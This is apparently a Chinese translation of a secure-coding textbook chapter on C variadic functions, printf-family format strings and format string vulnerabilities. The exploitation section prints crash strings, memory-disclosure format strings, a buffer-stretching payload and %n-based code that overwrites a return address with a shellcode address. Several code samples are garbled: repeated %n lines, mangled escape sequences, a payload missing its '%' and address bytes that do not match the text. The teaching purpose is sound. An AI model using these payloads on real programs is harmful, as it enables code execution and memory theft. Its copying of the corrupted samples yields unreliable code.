`<stdarg.h>` 头文件声明一个类型并定义四个宏，用于遍历在编译时被调用函数未知其数量和类型的参数列表。POSIX 定义了旧版头文件 `<varargs.h>`，其历史早于 C 语言标准化，并提供与 `<stdarg.h>` 类似的功能 [ISO/IEC/IEEE 9945:2009]。较旧的 `<varargs.h>` 头文件已被弃用，改用 `<stdarg.h>`。两种方法都要求用户不得违反开发人员与可变参数函数用户之间的协议。此处描述了较新的 C 标准版本。

可变参数函数使用部分参数列表后跟省略号表示法进行声明。例如，示例 6.2 中所示的可变参数 `average()` 函数接受单个固定参数，后跟可变参数列表。对变量列表中的参数不执行类型检查。一个或多个固定参数位于省略号表示法之前，省略号必须是参数列表中的最后一个标记。

### 示例 6.2. 可变参数 average() 函数的实现

点击此处查看代码图像

```
01 int average(int first, ...) {
02   int count = 0, sum = 0, i = first;
03   va_list marker;
04
05   va_start(marker, first);
06   while (i != -1) {
07     sum += i;
08     count++;
09     i = va_arg(marker, int);
10   }
11   va_end(marker);
12   return(sum ? (sum / count) : 0);
13 }
```

带有可变数量参数的函数只需在函数调用中指定所需数量的参数即可调用：

```
average(3, 5, 8, -1);
```

`<stdarg.h>` 头文件定义了示例 6.3 中所示的用于实现可变参数函数的 va_start()、va_arg() 和 va_end() 宏，以及本示例中未使用的 va_copy() 宏。所有这些宏都作用于 va_list 数据类型，参数列表使用 va_list 类型声明。例如，示例 6.2 第 3 行中的 marker 变量声明为 va_list 类型。va_start() 宏初始化参数列表，并且必须在 marker 可用之前调用。在 average() 实现中，第 5 行调用 va_start() 并传递 marker 和最后一个固定参数（first）。这个固定参数允许 va_start() 确定第一个可变参数的位置。va_arg() 宏需要一个已初始化的 va_list 和下一个参数的类型。该宏返回下一个参数，并根据类型大小递增参数指针。average() 函数第 9 行调用 va_arg() 宏以访问第二个到最后一个参数。最后，在函数返回之前调用 va_end() 以执行任何必要的清理。如果在返回之前未调用 va_end() 宏，则行为未定义。

参数列表的终止条件是实现函数的程序员与使用函数的程序员之间的协议。在此 average() 函数实现中，可变参数列表的终止由值为 -1 的参数指示。如果调用函数的程序员忽略提供此参数，average() 函数将无限期地继续处理下一个参数，直到遇到 -1 值或发生故障。

示例 6.3 显示了 Visual C++ 实现的 va_list 类型以及 va_start()、va_arg() 和 va_end() 宏。

将 va_list 类型定义为字符指针是一种明显的实现，适用于 Visual C++ 和 GCC 在 x86-32 上生成的按顺序排列的参数。

- 2. C99 添加了 va_copy() 宏。

### 示例 6.3. 可变参数宏的示例定义

点击此处查看代码图像

```
1 #define _ADDRESSOF(v) (&(v))
2 #define _INTSIZEOF(n) \
3     ((sizeof(n) + sizeof(int) - 1) & ~(sizeof(int) - 1))
4 typedef char * va_list;
5 #define va_start(ap, v) (ap = (va_list)_ADDRESSOF(v) + _INTSIZEOF(v))
6 #define va_arg(ap, t) (*(t *)((ap += _INTSIZEOF(t)) - _INTSIZEOF(t)))
7 #define va_end(ap) (ap = (va_list)0)
```

图 6.1 说明了在这些系统上调用 average(3, 5, 8, -1) 函数时，参数如何在堆栈上按顺序排列。字符指针由 va_start() 初始化，以引用最后一个固定参数之后的参数。va_start() 宏将参数大小添加到最后一个固定参数的地址。当 va_start() 返回时，va_list 指向第一个可选参数的地址。





| | 参数 1 | 参数 2 | 参数 3 |
|---|---|---|---|
| 00 00 00 03 | 00 00 00 05 | 00 00 00 08 | FF FF FF FF |

最后一个固定参数 (v)
参数指针 (ap)

### 图 6.1. 将 va_list 类型作为字符指针

并非所有系统都将 `va_list` 类型定义为字符指针。某些系统将 `va_list` 定义为指针数组，而其他系统则在寄存器中传递参数。当参数在寄存器中传递时，`va_start()` 可能需要分配内存来存储参数。在这种情况下，`va_end()` 宏用于释放已分配的内存。

## 参数传递和命名约定

Visual C++ 支持以下调用约定：

- **__cdecl**

  这是 C 和 C++ 程序的默认调用约定。参数以逆序压入堆栈。`__cdecl` 调用约定要求每个函数调用都包含堆栈清理代码。此调用约定支持使用可变参数函数，因为堆栈由调用者清理。在支持可变参数函数时，这是一个要求，因为编译器在不检查实际调用的情况下无法确定传递了多少个参数。

- **__stdcall**

  `__stdcall` 调用约定用于调用 Win32 API 函数。此调用约定不能与可变参数函数一起使用，因为被调用的函数会清理堆栈。这意味着编译器在生成从堆栈弹出参数的代码时，无法预先确定将向函数传递多少个参数。

- **__fastcall**

  `__fastcall` 调用约定指定，尽可能在寄存器中传递函数参数。前两个双字或更小的参数在 `ecx` 和 `edx` 寄存器中传递；所有其他参数从右到左传递。被调用的函数从堆栈中弹出参数。

### 6.2. 格式化输出函数

格式化输出函数的实现因其历史而异。C 标准定义的格式化输出函数包括以下内容：

- `fprintf()` 根据格式字符串的内容将输出写入流。流、格式字符串和可变参数列表作为参数提供。
- `printf()` 与 `fprintf()` 等效，只不过 `printf()` 假设输出流为 `stdout`。
- `sprintf()` 与 `fprintf()` 等效，只不过输出写入数组而非流。C 标准规定，在写入的字符末尾添加空字符。
- `snprintf()` 与 `sprintf()` 等效，只不过指定了要写入的最大字符数 `n`。如果 `n` 非零，则超出第 `n-1` 个字符的输出字符会被丢弃而非写入数组，并在写入数组的字符末尾添加空字符。¹
- `vfprintf()`、`vprintf()`、`vsprintf()` 和 `vsnprintf()` 分别与 `fprintf()`、`printf()` 和 `snprintf()` 等效，只是将可变参数列表替换为类型为 `va_list` 的参数。当参数列表在运行时确定时，这些函数非常有用。

1. `snprintf()` 函数在 C99 标准中引入，以提高标准库的安全性。

另一个由 POSIX 而非 C 规范定义的格式化输出函数是 `syslog()`。`syslog()` 函数接受优先级参数、格式说明以及格式所需的任何参数，并向系统日志记录器（`syslog`）生成日志消息。`syslog()` 函数最早出现在 BSD 4.2 中，并受 Linux 和其他现代 POSIX 实现支持。它在 Windows 系统上不可用。

格式字符串的解释在 C 标准中定义。C 运行时通常遵循 C 标准，但通常包含非标准扩展。通常可以依赖特定 C 运行时的所有格式化输出函数以相同方式解释格式字符串，因为它们几乎总是使用共享子程序实现。

以下部分描述了 C 标准对格式字符串的定义、GCC 和 Visual C++ 实现，以及这些实现与 C 标准之间的一些差异。

## 格式字符串

格式字符串是由 _普通字符_（不包括 %）和 _转换规范_ 组成的字符序列。普通字符不做更改地复制到输出流。转换规范会消耗参数，根据相应的转换说明符对其进行转换，并将结果写入输出流。

转换规范以百分号 (%) 开头，并从左到右解释。大多数转换规范消耗单个参数，但它们可能消耗多个参数或不消耗参数。程序员必须将参数数量与指定的格式匹配。如果参数多于转换规范，则忽略多余的参数。如果没有足够的参数供所有转换规范使用，则结果未定义。

转换规范由可选字段（标志、宽度、精度和长度修饰符）和必需字段（转换说明符）组成，形式如下：

```
%[flags] [width] [.precision] [length-modifier] conversion-specifier
```

例如，在转换规范 `%-10.8ld` 中，- 是标志，10 是宽度，精度为 .8，字母 l 是长度修饰符，d 是转换说明符。此特定转换规范以十进制表示法打印 `long int` 参数，在至少十个字符宽的字段中，最少八位数字左对齐。

每个字段都是表示特定格式选项的单个字符或数字。最简单的转换规范仅包含 % 和转换说明符（例如，%s）。

### 转换说明符

转换说明符指示要应用的转换类型。转换说明符字符是唯一必需的格式字段，并且出现在任何可选格式字段之后。[表 6.1](#) 列出了 C 标准中的一些转换说明符，包括 n，它在许多漏洞利用中起关键作用。

### 表 6.1. 转换说明符

| 字符 | 输出格式 |
| :--- | :--- |
| d, i | 有符号 `int` 参数转换为带符号十进制，格式为 [-]dddd。 |
| o, u, x, X | 无符号 `int` 参数转换为无符号八进制 (o)、无符号十进制 (u) 或无符号十六进制表示法 (x 或 X)，格式为 dddd；x 转换使用字母 abcdef，X 转换使用字母 ABCDEF。 |
| f, F | 表示浮点数的 double 参数转换为十进制表示法，格式为 [-]ddd.ddd，其中小数点后的位数等于精度说明。 |
| n | 迄今为止成功写入流或缓冲区的字符数存储在参数所给地址的有符号整数中。不转换任何参数，但会消耗一个参数。默认情况下，Microsoft Visual Studio 中禁用 %n 转换说明符，但可以使用 `_set_printf_count_output()` 函数启用。 |
| s | 参数是指向字符类型数组首元素的指针。数组中的字符被写入，直到（但不包括）终止空字符。 |

### 标志

标志用于对齐输出并打印符号、空格、小数点以及八进制和十六进制前缀。格式说明中可以出现多个标志指令。标志字符在 C 标准中有描述。

### 宽度

宽度是一个非负十进制整数，指定要输出的最小字符数。如果输出的字符数少于指定宽度，则用空格字符填充宽度。
较小的宽度不会导致字段截断。如果转换结果比字段宽度宽，则字段会扩展以容纳转换结果。如果宽度说明是星号 (*)，则参数列表中的 int 参数提供该值。在参数列表中，宽度参数必须位于要格式化的值之前。

### 精度

精度是一个非负十进制整数，指定要打印的字符数、小数位数或有效数字位数。4 与宽度字段不同，精度字段可能导致输出截断或浮点值舍入。如果精度指定为 0 且要转换的值为 0，则不输出任何字符。如果精度字段是星号 (*)，则该值由参数列表中的 int 参数提供。精度参数必须在参数列表中位于要格式化的值之前。

4. 转换说明符决定精度字段的解释以及省略精度字段时的默认精度。

### 长度修饰符

长度修饰符指定参数的大小。长度修饰符及其含义列于表 6.2 中。如果长度修饰符与本表中未指定的任何转换说明符一起出现，则结果行为未定义。

### 表 6.2. 长度修饰符*

| 修饰符 | 含义 |
| :--- | :--- |
| hh | 指定后续 d、i、o、u、x 或 X 转换说明符适用于 signed char 或 unsigned char 参数（该参数已根据整数提升进行提升，但在打印前其值会转换为 signed char 或 unsigned char），或指定后续 n 转换说明符适用于指向 signed char 参数的指针。 |
| h | 指定后续 d、i、o、u、x 或 X 转换说明符适用于 short int 或 unsigned short int 参数（该参数已根据整数提升进行提升，但在打印前其值会转换为 short int 或 unsigned short int），或指定后续 n 转换说明符适用于指向 short int 参数的指针。 |
| l | 指定后续 d、i、o、u、x 或 X 转换说明符适用于 long int 或 unsigned long int 参数；后续 n 转换说明符适用于指向 long int 参数的指针；后续 c 转换说明符适用于 wint_t 参数；后续 s 转换说明符适用于指向 wchar_t 参数的指针；或对后续 A、a、E、e、F、f、G 或 G 转换说明符无影响。 |
| ll | 指定后续 d、i、o、u、x 或 X 转换说明符适用于 long long int 或 unsigned long long int 参数，或后续 n 转换说明符适用于指向 long long int 参数的指针。自 Visual Studio 2005 起，Microsoft 即支持此转换说明符。 |
| j | 指定后续 d、i、o、u、x 或 X 转换说明符适用于 intmax_t 或 uintmax_t 参数，或后续 n 转换说明符适用于指向 intmax_t 参数的指针。Visual Studio 2012 及更早版本不支持标准 j 长度修饰符或没有非标准类似物。因此，对于 Microsoft Visual Studio 版本，必须硬编码 intmax_t 为 int64_t 且 uintmax_t 为 uint64_t 的知识。Microsoft 计划在未来的 Microsoft Visual Studio 版本中支持 j 长度修饰符。 |





| 说明符 | 说明 |
|---|---|
| z | 指定后续 d、i、o、u、x 或 X 转换说明符适用于 size_t 或相应的有符号整数类型参数，或后续 n 转换说明符适用于指向与 size_t 参数对应的有符号整数类型的指针。z 长度修饰符在 Visual C++ 中不受支持。相反，Visual C++ 使用 I 长度修饰符。Microsoft 已提交功能请求，以在未来版本的 Microsoft Visual Studio 中添加对 z 长度修饰符的支持。 |
| t | 指定后续 d、i、o、u、x 或 X 转换说明符适用于 ptrdiff_t 或相应的无符号整数类型参数，或后续 n 转换说明符适用于指向 ptrdiff_t 参数的指针。t 长度修饰符在 Visual C++ 中不受支持。相反，Visual C++ 使用 I 长度修饰符。Microsoft 计划在未来版本的 Microsoft Visual Studio 中支持 t 长度修饰符。 |
| L | 指定后续 a、A、e、E、f、F、g 或 G 转换说明符适用于 long double 参数。 |

*来源：[ISO/IEC 2011]*

### GCC

GCC 对格式化输出函数的实现符合 C 标准，但也实现了 POSIX 扩展。

### Limits

GCC 版本 3.2.2 中的格式化输出函数处理的宽度和精度字段最高可达 INT_MAX（x86-32 上为 2,147,483,647）。格式化输出函数还会以 int 类型保存并返回输出字符数。即使该计数超过 INT_MAX，它也会继续递增，这会导致有符号整数溢出并产生有符号负数。但是，如果将其解释为无符号数，则在发生无符号溢出之前，计数是准确的。计数值可以成功递增通过所有可能的位模式，这一事实在我们稍后本章中研究利用技术时起着重要作用。

### Visual C++

Visual C++ 中格式化输出函数的实现基于 C 标准和 Microsoft 特定的扩展。

### Introduction

至少某些 Visual C++ 实现中的格式化输出函数共享格式字符串规范的通用定义。因此，格式字符串由名为 _output() 的通用函数解释。_output() 函数解析格式字符串，并根据从格式字符串读取的字符和当前状态确定适当的操作。

### Limits

_output() 函数将宽度存储为有符号整数。支持最高可达 INT_MAX 的宽度。因为 _output() 函数不会尝试检测或处理有符号整数溢出，超过 INT_MAX 的值可能导致意外结果。

_output() 函数将精度存储为有符号整数，但使用 512 字符的转换缓冲区，这将最大精度限制为 512 个字符。表 6.3 显示了精度值和范围的结果行为。

### Table 6.3. Precision under Visual C++

| 精度 | 结果 |
|---|---|
| p < 0 | 默认精度 |
| 0 | 如果要转换的值为 0，则结果是不输出任何字符 |
| 1 < p < 512 | p |
| 512 < p < INT_MAX (0x7FFFFFFF) | 512 |
| p >= INT_MAX+1 (0x80000000) | 默认精度 |

字符输出计数器也表示为有符号整数。但是，与 GCC 实现不同，如果该值变为负数，_output() 的主循环会退出，这防止了 INT_MAX+1 到 UINT_MAX 范围内的值。

### Length Modifier

Visual Studio 2012 不支持 C 的 h、j、z 和 t 长度修饰符。但是，它提供了 I32 长度修饰符，其行为与 I 长度修饰符相同，以及 I64 长度修饰符，其近似于 ll 长度修饰符；也就是说，I64 打印 long long int 的完整值，但在与 n 转换说明符一起使用时仅写入 32 位。

### 6.3. 利用格式化输出函数

2000 年 6 月，当 WU-FTP 中发现一个 _格式字符串漏洞_ 时，格式化输出成为安全社区关注的焦点。5 当格式字符串（或字符串的一部分）由用户或其他不可信来源提供时，可能会发生格式字符串漏洞。当格式化输出例程写入数据结构边界之外时，可能会发生缓冲区溢出。本节中包含的示例概念验证利用是使用 Visual C++ 开发并在 Windows 上测试的，但底层漏洞在许多平台上都很常见。

5 参见 www.kb.cert.org/vuls/id/9283。

### Buffer Overflow

写入字符数组（例如 sprintf()）的格式化输出函数假设任意长度的缓冲区，这使它们容易发生缓冲区溢出。示例 6.4 显示了涉及 sprintf() 调用的缓冲区溢出漏洞。该函数写入固定长度缓冲区，用用户提供的字符串（可能是恶意的）替换格式字符串中的 %s 转换说明符。任何长于 495 字节的字符串都会导致越界写入（512 字节 – 16 字节字符 – 1 空字节）。

### Example 6.4. Formatted Output Function Susceptible to Buffer Overflow

Click here to view code image

```
1 char buffer[512];
2 sprintf(buffer, "Wrong command: %s\n", user);
```

缓冲区溢出不一定如此明显。示例 6.5 显示了一个包含编程缺陷的短程序，该缺陷可被利用以导致缓冲区溢出 [Scut 2001]。

### Example 6.5. Stretchable Buffer

Click here to view code image

```
1 char outbuf[512];
2 char buffer[512];
3 sprintf(
4 buffer,
5 "ERR Wrong command: %.400s",
6 user
7 );
8 sprintf(outbuf, buffer);
```

第 3 行的 sprintf() 调用无法直接利用，因为 %.400s 转换说明符将写入的字节数限制为 400。可以使用同一调用间接攻击第 8 行的 sprintf() 调用，例如，通过为 user 提供以下值：

```
$4974\x3c\x3d\xff\xbf\xnops<shellcode>
```

第 3–7 行的 sprintf() 调用将此字符串插入 buffer。然后，buffer 数组作为格式字符串参数传递给第 8 行的第二个 sprintf() 调用。$4974 格式规范指示 sprintf() 从栈中读取一个虚拟参数并向 buffer 写入 497 个字符。包括格式字符串中的普通字符，现在写入的字符总数超过了 outbuf 长度 4 个字节。

可以操纵用户输入，使用恶意格式字符串参数中提供的利用代码地址（0xbfffd33c）覆盖返回地址。当当前函数退出时，控制权以与栈粉碎攻击（参见第 2.3 节）相同的方式转移到利用代码。

这是一个格式字符串漏洞，因为格式字符串由用户操纵以利用程序。此类情况通常深藏在复杂的软件系统中，并不总是显而易见。例如，qpopper 版本 2.53 及更早版本包含此类漏洞。6

6. 参见 www.auscert.org/render.html?P=81。

在此情况下，编程缺陷在于第 8 行将 sprintf() 不当地用作字符串复制函数，而应使用 strcpy() 或 strncpy()。矛盾的是，将此 sprintf() 调用替换为 strcpy() 调用可消除漏洞。

### Output Streams

写入流而不是文件（例如 printf()）的格式化输出函数也容易受到格式字符串漏洞的影响。

示例 6.6 中显示的简单函数包含格式字符串漏洞。如果 user 参数可以由用户完全或部分控制，则该程序可以被利用以使程序崩溃、查看栈内容、查看内存内容或覆盖内存。以下各节将详细介绍每种利用。

### Example 6.6. Exploitable Format String Vulnerability

```
1 int func(char *user) {
2 printf(user);
3 }
```

### Crashing a Program

通常在程序崩溃时发现格式字符串漏洞。对于大多数 UNIX 系统，无效指针访问会向进程发送 SIGSEGV 信号。除非捕获并处理，否则程序将异常终止并转储核心。同样，在 Windows 中尝试读取未映射地址会导致常规保护故障，随后异常终止程序。通常可以通过使用以下格式字符串调用格式化输出函数来触发无效指针访问或未映射地址读取：

```
printf("%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s");
```

%s 转换说明符显示执行栈中相应参数指定的地址处的内存。由于此示例中未提供字符串参数，printf() 会从栈中读取任意内存位置，直到格式字符串耗尽或遇到无效指针或未映射地址。

### Viewing Stack Content

不幸的是，使许多程序崩溃相对容易——但这只是问题的开始。攻击者还可以利用格式化输出函数来检查内存内容。这些信息通常用于进一步利用。

如第 6.6.1 节所述，格式化输出函数接受可变数量的参数，这些参数通常在栈中提供。图 6.2 显示了 Visual C++ 为简单 printf() 调用生成的汇编代码示例。参数以逆序压入栈中。因为在 x86-32 上栈向低内存增长（每次压入后栈指针递减），参数在内存中出现的顺序与 printf() 调用中的顺序相同。

![](img/306ff08bf9633cc820247ee762b7c9da_202_0.png)

### Figure 6.2. Disassembled printf() call

图 6.3 显示了 printf() 调用后的内存内容。2 格式字符串的地址 0x0ef84201 出现在内存中，后跟参数值 1、2 和 3。参数前面的内存（图中未显示）包含 printf() 的栈帧。参数后面的内存包含调用函数的自动变量，包括格式字符数组 0x2e253038 的内容。





![](img/306ff08bf9633cc820247ee762b7c9da_203_0.png)

图 6.3. 查看栈的内容

- 7. 图 6.3 中的字节在使用小端对齐时，在内存中出现的方式与其完全相同。

本示例中的格式字符串 `%08x.%08x.%08x.%08x` 指示 `printf()` 从栈中检索四个参数，并将其显示为八位数填充的十六进制数。然而，对 `printf()` 的调用仅在栈上放置了三个参数。在这种情况下，第四个转换说明符显示的内容是什么？

包括 `printf()` 在内的格式化输出函数使用一个内部变量来标识下一个参数的位置。该参数指针最初指向第一个参数（值 1）。随着每个参数被相应的格式说明符消耗，参数指针会按参数长度递增，如图 6.3 顶部的箭头所示。栈的内容或栈指针未被修改，因此当控制权返回到调用程序时，执行将按预期继续。

格式字符串中的每个 `%08x` 从参数指针标识的位置读取一个它解释为 `int` 的值。每个格式字符串输出的值显示在图 6.3 中的格式字符串下方。前三个整数对应于 `printf()` 函数的三个参数。第四个“整数”包含格式字符串的前 4 个字节——即 `%08x` 的 ASCII 码。格式化输出函数将以这种方式继续显示内存内容，直到在格式字符串中遇到空字节。

在显示当前执行函数的其余自动变量后，`printf()` 显示当前执行函数的栈帧（包括当前执行函数的返回地址和参数）。当 `printf()` 顺序遍历栈内存时，它会为调用函数、调用该函数的函数等显示相同的信息，一直到调用栈。使用此技术，可以重建栈内存的大部分内容。攻击者可以使用这些数据来确定程序的偏移量和其他信息，以进一步利用此或其他漏洞。

## 移动参数指针

> 在 x86-32 上，格式化输出函数内的参数指针每次可以递增 4 或 8 字节。对于大多数转换说明符（例如 d、i、o、u、x 和 X），按 4 字节递增是典型的。指定长度修饰符 h 或 hh（如果受支持）会导致函数将数据解释为 char 或 short，但由于在将有符号或无符号字符或短整数压入栈时会应用整数提升规则，参数指针仍然只递增 4 字节。按 8 字节递增相对容易。因为在 x86-32 上，ll 长度修饰符是一个 64 位值，所以参数指针递增 8。Microsoft 的 %I64 长度修饰符表现类似。a、A、e、E、f、F、g 或 G 转换说明符也可用于输出 64 位浮点数，因此会使参数指针递增 8。但是，如果浮点子系统未加载，使用浮点转换说明符可能导致程序异常终止。

## 查看内存内容

攻击者可以使用在指定地址显示内存的格式说明来检查任意地址的内存。例如，`%s` 转换说明符会将参数指针指定的地址处的内存显示为 ASCII 字符串，直到遇到空字节。如果攻击者可以操纵参数指针以引用特定地址，`%s` 转换说明符将输出该位置的内存。

如前所述，可以使用 `%x` 转换说明符在内存中推进参数指针，其可移动的距离仅受格式字符串大小的限制。由于参数指针最初遍历包含调用函数自动变量的内存，攻击者可以将地址插入到调用函数中的自动变量（或参数指针可引用的任何其他位置）中。如果格式字符串作为自动变量存储，地址可以插入到字符串的开头。例如，地址 `0x0142f5dc` 可以表示为 32 位小端编码字符串 `\xdc\xf5\x42\x01`。`printf()` 函数将这些字节视为普通字符，并输出相应的可显示 ASCII 字符（如果已定义）。如果格式字符串位于其他位置（例如，数据段或堆段），攻击者更容易将地址存储在更靠近参数指针的位置。

通过串联这些元素，攻击者可以创建以下形式的格式字符串，以查看指定地址的内存：

```
address advance-argptr %s
```

图 6.4 显示了这种形式的格式字符串示例：`\xdc\xf5\x42\x01\x8\xb\xb\xb\xb`。表示地址的十六进制常量作为普通字符输出。它们不消耗任何参数，也不推进参数指针。一系列三个 `%x` 转换说明符将参数指针推进 12 字节到达格式字符串的开头。`%s` 转换说明符显示格式字符串开头提供的地址处的内存。在此示例中，`printf()` 从 `0x0142f5dc` 显示内存，直到遇到 `\0` 字节。通过在 `printf()` 调用之间推进地址，可以映射整个地址空间。

![](img/306ff08bf9633cc820247ee762b7c9da_204_0.png)

图 6.4. 查看特定位置的内存

并不总是可以使用一系列 4 字节跳跃将参数指针推进到引用格式字符串的开头（请参阅侧边栏“移动参数指针”）。但是，可以重新定位格式字符串中的地址，以便通过在格式字符串前加一个、两个或三个字符，使其可以通过一系列 4 字节跳跃到达。

查看任意地址的内存可以帮助攻击者开发其他更具破坏性的漏洞利用，例如在受攻破的机器上执行任意代码。

## 覆盖内存

格式化输出函数尤其危险，因为大多数程序员不了解其功能（例如，它们可以使用 `%n` 转换说明符将有符号整数值写入指定地址）。将整数写入任意地址的能力可用于在受攻破的系统上执行任意代码。

`%n` 转换说明符最初是为了帮助对齐格式化输出字符串而创建的。它将成功输出的字符数写入作为参数提供的整数地址。例如，在执行以下程序片段后：

```
int i;
printf("hello\n%n", (int *)&i);
```

变量 `i` 被赋值为 5，因为在遇到 `%n` 转换说明符之前写入了五个字符（h-e-l-l-o）。使用 `%n` 转换说明符，攻击者可以将整数值写入地址。在没有长度修饰符的情况下，`%n` 转换说明符将写入 `int` 类型的值。也可以提供长度修饰符以更改写入值的大小。以下程序片段将写入的字符数写入各种类型和大小的整数变量：

```
01 char c;
02 short s;
03 int i;
04 long l;
05 long long ll;
06
07 printf("hello %hn.", &c);
08 printf("hello %n.", &i);
09 printf("hello %n.", &i);
10 printf("hello %n.", &i);
11 printf("hello %n.", &i);
```

例如，这可能允许攻击者写出 32 位或 64 位地址。要利用此安全缺陷，攻击者需要将任意值写入任意地址。不幸的是，有几种技术可用于此目的。

地址可以使用与检查指定地址处内存相同的技术来指定。以下调用：

```
printf("\xdc\xf5\x42\x42\x01\x08\x80\x8c\x08%n");
```

将写入对应于输出字符数的整数值到地址 `0x0142f5dc`。在此示例中，写入的值（28）等于三个八字符宽的十六进制字段加上 4 个地址字节。当然，攻击者不太可能用此值覆盖地址。攻击者更有可能用某些 shellcode 的地址来覆盖该地址（该地址可能是栈上的返回地址）。但是，这些地址通常是大数字。

格式函数写入的字符数取决于格式字符串。如果攻击者可以控制格式字符串，他或她可以使用带有指定宽度或精度的转换说明符来控制写入的字符数。例如：

单击此处查看代码图像：

```
1 int i;
2 printf ("%10u%n", 1, &i); /* i = 10 */
3 printf ("%100u%n", 1, &i); /* i = 100 */
```

两个格式字符串各消耗两个参数。第一个参数是被 `%n` 转换说明符消耗的整数值。输出的字符数（一个整数值）被写入第二个参数指定的地址。

尽管宽度和精度字段控制输出的字符数，但基于实现（如前一章“Visual C++”和“GCC”部分中所述）的字段大小存在实际限制。在大多数情况下，不可能创建单个转换说明符来写出足够大以作为地址的数字。

如果不可能一次性写入 4 字节地址，则可能分阶段写入地址 [Scut 2001]。在大多数复杂指令集计算机（CISC）架构上，可以按以下方式写入任意地址：

- 1. 写入 4 字节。
- 2. 递增地址。
- 3. 再写入 4 字节。

此技术的副作用是覆盖目标内存后面的 3 个字节。图 6.5 显示了如何使用此过程将 `foo` 中的内存覆盖为地址 `0x80402010`。它还显示了对以下双字（由变量 `bar` 表示）的影响。

![](img/306ff08bf9633cc820247ee762b7c9da_205_0.png)

图 6.5. 分四个阶段写入地址

每次递增地址时，低内存字节中会保留一个尾随值。此字节在大端架构中是低序字节。此过程可以使用一系列小（< 255）整数值来写入大整数值（地址）。该过程也可以反转——在递减地址的同时从高内存写入低内存。

图 6.5 中的格式化输出调用每个格式字符串仅执行一次写入。多次写入可以在



单次调用格式化输出函数，如下所示：

单击此处查看代码图像

```c
printf ("%16u%n%16u%n%32u%n%64u%n",
    1, (int *) &foo[0], 1, (int *) &foo[1],
    1, (int *) &foo[2], 1, (int *) &foo[3]);
```

将多次写入合并到单个格式字符串中的唯一区别在于，计数器会随着每个字符的输出而继续递增。例如，第一个 %16u%n 序列将值 16 写入指定地址，但第二个 %16u%n 序列写入 32 个字节，因为计数器未被重置。

图 6.5 中使用的地址 0x80402010 简化了写入过程，因为每个字节（以小端格式表示）都大于前一个字节（即 10 - 20 - 40 - 80）。但如果字节不是按递增顺序排列呢？如何才能由递增计数器输出较小的值？

解决方案其实很简单。只需保留低序字节，因为随后的三个高序字节会被覆盖。由于每个字节的范围是 0x00-0xFF，可以向后续写入添加 0x100（256 的十进制值）。每次后续写入都可以输出较大的值，同时对 0x100 取模的余数保留所需的低序字节。

示例 6.7 显示了用于将地址写入指定内存位置的代码。这将创建以下形式的格式字符串：

```
% width u%n width u%n width u%n width u%n
```

其中 width 的值被计算以生成每个 %n 转换说明的正确值。此代码可进一步泛化，以创建任何地址的正确格式字符串。

### 示例 6.7. 写入地址的利用代码

单击此处查看代码图像

```c
01 unsigned int already_written, width_field;
02 unsigned int write_byte;
03 char buffer[256];
04
05 already_written = 506;
06
07 // first byte
08 write_byte = 0x3C8;
09 already_written %= 0x100;
10
11 width_field = (write_byte - already_written) % 0x100;
12 if (width_field < 10) width_field += 0x100;
13 sprintf (buffer, "%*u%n", width_field);
14 strcat (format, buffer);
15
16 // second byte
17 write_byte = 0x3FA;
18 already_written += width_field;
19 already_written %= 0x100;
20
21 width_field = (write_byte - already_written) % 0x100;
22 if (width_field < 10) width_field += 0x100;
23 sprintf (buffer, "%*u%n", width_field);
24 strcat (format, buffer);
25
26 // third byte
27 write_byte = 0x442;
28 already_written += width_field;
29 already_written %= 0x100;
30
31 width_field = (write_byte - already_written) % 0x100;
32 if (width_field < 10) width_field += 0x100;
33 sprintf (buffer, "%*u%n", width_field);
34 strcat (format, buffer);
35
36 // fourth byte
37 write_byte = 0x501;
38 already_written += width_field;
39 already_written %= 0x100;
40 width_field = (write_byte - already_written) % 0x100;
41 if (width_field < 0) width_field += 0x100;
42 sprintf(buffer, "%*u%n", width_field);
43 strcat(format, buffer);
```

如所示的代码使用三个无符号整数：`already_written`、`width_field` 和 `write_byte`。`write_byte` 变量包含要写入的下一个字节的值。`already_written` 变量计算输出的字符数（应与格式化输出函数的输出计数器对应）。`width_field` 存储生成 `%n` 所需值所需的转换说明的宽度字段。

所需宽度通过将要写入的字节值对 0x100 取模后减去已输出的字符数来确定（较大的宽度无关紧要）。差值是将输出计数器的值从当前值增加到所需值所需的输出字符数。为了跟踪输出计数器的值，每次写入后都会将前一个转换说明的宽度字段值加到已写入的字节上。

使用转换说明 `%u` 输出整数可能会导致最多输出十个字符（假设为 32 位整数值）。由于宽度说明永远不会导致值被截断，小于十的宽度可能会输出未知数量的字符。示例 6.7 中包含第 12、22、31 和 41 行，以准确预测输出计数器的值。

示例 6.8 中显示的最终利用代码将创建以下形式的字符串序列：

- 四组虚拟整数/地址对
- 推进参数指针的指令
- 覆盖地址的指令

### 示例 6.8. 覆盖内存

单击此处查看代码图像

```c
01	unsigned char exploit[1024] = "\x90\x90\x90...\x90";
02	char format[1024];
03
04	strcpy(format, "\xaa\xaa\xaa\xaa");
05	strcat(format, "\xdc\xf5\xf4\x2f\x01");
06	strcat(format, "\xaa\xaa\xaa\xaa");
07	strcat(format, "\xdd\xf5\xf4\x2f\x01");
08	strcat(format, "\xaa\xaa\xaa\xaa");
09	strcat(format, "\xde\xf5\xf4\x2f\x01");
10	strcat(format, "\xaa\xaa\xaa\xaa");
11	strcat(format, "\xdf\xf5\xf4\x2f\x01");
12
13	for (i=0; i < 61; i++) {
14		strcat(format, "%8x");
15	}
16
17	/* code to write address goes here */
18
19	printf(format);
```

第 4–11 行定义四对虚拟整数/地址对。第 4、6、8 和 10 行在格式字符串中插入与 `%u` 转换说明对应的虚拟整数参数。只要这些虚拟整数不包含空字节，其值即无关紧要。第 5、7、9 和 11 行指定将地址 `0x012f45dc`（栈上的返回地址）覆盖为利用代码地址所需的值序列。第 13–15 行写入适当数量的 `%x` 转换说明，以将参数指针推进到格式字符串的开头和第一个虚拟整数/地址对。

## 国际化

由于国际化，格式字符串和消息文本通常被移至程序在运行时打开的外部 `catalogs` 或文件中。格式字符串是必要的，因为参数的顺序可能因语言环境而异。这也意味着使用 catalogs 的程序必须将变量作为格式字符串传递。由于这是格式化输出函数的合法且必要的用途，诊断格式字符串不是字面量的情况可能会导致过多的误报。

攻击者可以通过修改这些文件的内容来更改程序中格式和字符串的值。因此，应保护此类文件以防止其内容被更改。

还必须防止攻击者用自己的消息文件替换通常使用的文件。这可能通过设置搜索路径、环境变量或逻辑名称来限制访问来实现。（查找此类程序组件的繁琐规则很常见。）

## 宽字符格式字符串漏洞

